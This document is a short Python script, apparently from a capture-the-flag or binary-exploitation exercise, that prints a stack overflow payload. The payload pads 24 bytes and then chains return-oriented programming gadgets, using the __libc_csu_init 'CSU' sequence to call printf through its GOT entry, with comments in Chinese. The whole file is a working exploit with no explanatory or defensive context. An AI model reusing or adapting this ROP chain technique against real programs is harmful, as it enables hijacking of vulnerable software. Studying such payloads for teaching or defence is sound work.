
#!/usr/bin/env python3
import sys

def p64(value):
    return value.to_bytes(8, byteorder="little")

payload = (
    b"A" * 24

    # ret：调整栈对齐
    + p64(0x401a40)

    # pop rbx, rbp, r12, r13, r14, r15
    + p64(0x401a2a)
    + p64(0)           # rbx
    + p64(1)           # rbp
    + p64(0x602038)    # r12 = printf@GOT
    + p64(0x401ac0)    # r13 = printf format string
    + p64(0x41)        # r14 = 'A'
    + p64(0)           # r15 = 0

    # CSU 调用 gadget
    + p64(0x401a10)

    # CSU cleanup：add rsp, 8
    + p64(0)

    # pop rbx, rbp, r12, r13, r14, r15
    + p64(0)
    + p64(0)
    + p64(0)
    + p64(0)
    + p64(0)
    + p64(0)

    # printf 返回后退出
    + p64(0x4016e0)
)

sys.stdout.buffer.write(payload)
